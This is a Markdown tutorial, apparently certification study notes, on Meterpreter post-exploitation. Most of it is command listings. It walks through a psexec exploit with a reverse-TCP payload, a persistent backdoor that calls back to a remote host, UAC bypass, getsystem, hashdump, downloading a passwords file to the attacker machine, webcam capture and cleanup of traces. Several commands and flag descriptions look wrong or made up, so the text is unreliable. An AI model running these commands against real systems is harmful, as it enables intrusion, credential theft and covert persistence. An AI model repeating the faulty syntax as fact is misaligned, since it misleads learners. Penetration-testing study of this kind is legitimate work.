### Advanced Meterpreter Techniques

Once you have successfully delivered a payload to a target system using Metasploit or MSFvenom, the next step is leveraging Meterpreter for post-exploitation activities. This guide covers advanced techniques and commands that can be used to enhance your operational security, persistence, and overall effectiveness during penetration testing.

#### Table of Contents

1. **Meterpreter Overview**
2. **Post-Exploitation Commands**
3. **Persistence Techniques**
4. **Privilege Escalation**
5. **Data Exfiltration**
6. **Cleanup and Egress**

### 1. Meterpreter Overview

**What is Meterpreter?**
Meterpreter is a highly interactive, multi-functional payload that provides an extensive set of commands for post-exploitation activities. It allows you to interact with the target system in real-time, execute arbitrary code, and perform various tasks such as file manipulation, process management, network communication, and more.

**Key Features:**

- **Interactive Shell:** Provides a command-line interface similar to PowerShell or cmd.exe.
- **File System Access:** Read, write, delete files, and manage directories.
- **Process Management:** Start, stop, migrate processes, and inject code into running processes.
- **Network Communication:** Establish reverse shells, bind shells, and perform network reconnaissance.
- **Persistence Mechanisms:** Create persistent backdoors that survive system reboots.

### 2. Post-Exploitation Commands

#### Basic Navigation and Information Gathering

**List Processes:**
```plaintext
meterpreter > ps
```

**Get System Information:**
```plaintext
meterpreter > sysinfo
```

**Check Running Services:**
```plaintext
meterpreter > service_list
```

**Enumerate Users:**
```plaintext
meterpreter > getuid
meterpreter > enumusers
```

#### File and Directory Manipulation

**List Files in a Directory:**
```plaintext
meterpreter > ls /path/to/directory
```

**Read a File:**
```plaintext
meterpreter > cat /path/to/file.txt
```

**Write to a File:**
```plaintext
meterpreter > write_file /path/to/file.txt "content"
```

#### Process Management

**Start a New Process:**
```plaintext
meterpreter > migrate <pid>
```

**Inject Code into a Running Process:**
```plaintext
meterpreter > inject -i 12345 -f C:\Windows\System32\calc.exe
```

**Kill a Process:**
```plaintext
meterpreter > kill <pid>
```

#### Network Communication

**Establish Reverse Shell:**
```plaintext
meterpreter > migrate <stable_pid>
meterpreter > run autoroute -s 192.168.0.0/24 -n 10.0.0.1
meterpreter > portfwd add -l 443 -p 443 -r 192.168.0.100
```

**Bind Shell:**
```plaintext
meterpreter > bind -p tcp <local_port>
```

### 3. Persistence Techniques

#### Create a Persistent Backdoor

**Windows Service Creation:**
```plaintext
meterpreter > run persistence -X -i 60 -r 192.168.0.100 -p 443 -K -U
```

- `-X`: Use the current Meterpreter session.
- `-i 60`: Interval in seconds between reconnection attempts.
- `-r 192.168.0.100`: Remote host IP address.
- `-p 443`: Port to connect back to.
- `-K`: Kill existing persistence mechanisms.
- `-U`: Use the user's credentials for persistence.

**Registry Key Creation:**
```plaintext
meterpreter > run autoroute -s 192.168.0.0/24 -n 10.0.0.1
meterpreter > run persistence -X -i 3600 -r 192.168.0.100 -p 443 -K -U -R "HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
```

- `-R`: Registry key to use for persistence.

### 4. Privilege Escalation

#### Check Current User Privileges
```plaintext
meterpreter > getuid
```

**Exploit Local Vulnerabilities:**
```plaintext
meterpreter > run post/windows/local/bypassuac
```

**Check for Sensitive Files and Credentials:**
```plaintext
meterpreter > hashdump
meterpreter > getsystem
```

### 5. Data Exfiltration

#### Transfer Files to Attacker Machine:
```plaintext
meterpreter > download /path/to/file.txt C:\Users\user\Desktop\file.txt
```

**Upload Files from Attacker Machine:**
```plaintext
meterpreter > upload C:\Users\user\Desktop\file.txt /path/to/destination/
```

#### Capture Screenshots and Videos:
```plaintext
meterpreter > screenshot
meterpreter > webcam_snap
```

### 6. Cleanup and Egress

**Clean Up Artifacts:**
- **Delete Files:** Use `delete_file` command.
- **Remove Registry Keys:** Use `reg_del` command.

**Exit Meterpreter Session:**
```plaintext
meterpreter > exit
```

#### Example of a Full Post-Exploitation Workflow:

1. **Initial Exploit and Payload Delivery:**
   ```bash
   msfconsole
   use exploit/windows/smb/psexec
   set RHOST 192.168.0.100
   set LHOST 192.168.0.101
   set PAYLOAD windows/meterpreter/reverse_tcp
   run
   ```

2. **Meterpreter Session:**
   ```plaintext
   meterpreter > sysinfo
   meterpreter > getuid
   meterpreter > ps
   meterpreter > migrate <stable_pid>
   meterpreter > run persistence -X -i 60 -r 192.168.0.101 -p 443 -K -U
   ```

3. **Privilege Escalation:**
   ```plaintext
   meterpreter > getsystem
   meterpreter > hashdump
   ```

4. **Data Exfiltration:**
   ```plaintext
   meterpreter > download C:\Users\user\passwords.txt /root/htb/passwords.txt
   meterpreter > screenshot
   ```

5. **Cleanup and Egress:**
   ```plaintext
   meterpreter > delete_file C:\Users\user\.msf4\loot\20231010123456_192.168.0.100_passwords.txt
   meterpreter > exit
   ```

### Conclusion

Mastering Meterpreter's advanced techniques is crucial for effective penetration testing and post-exploitation activities. By understanding how to navigate the target system, manage processes, establish persistence, escalate privileges, exfiltrate data, and clean up after yourself, you can significantly enhance your operational security and overall effectiveness.

For more detailed information on specific commands and features, refer to the official Metasploit documentation or the [Meterpreter Post-Exploitation Guide](CPTS-PREP-OFFSec/shells-payloads/meterpreter.md).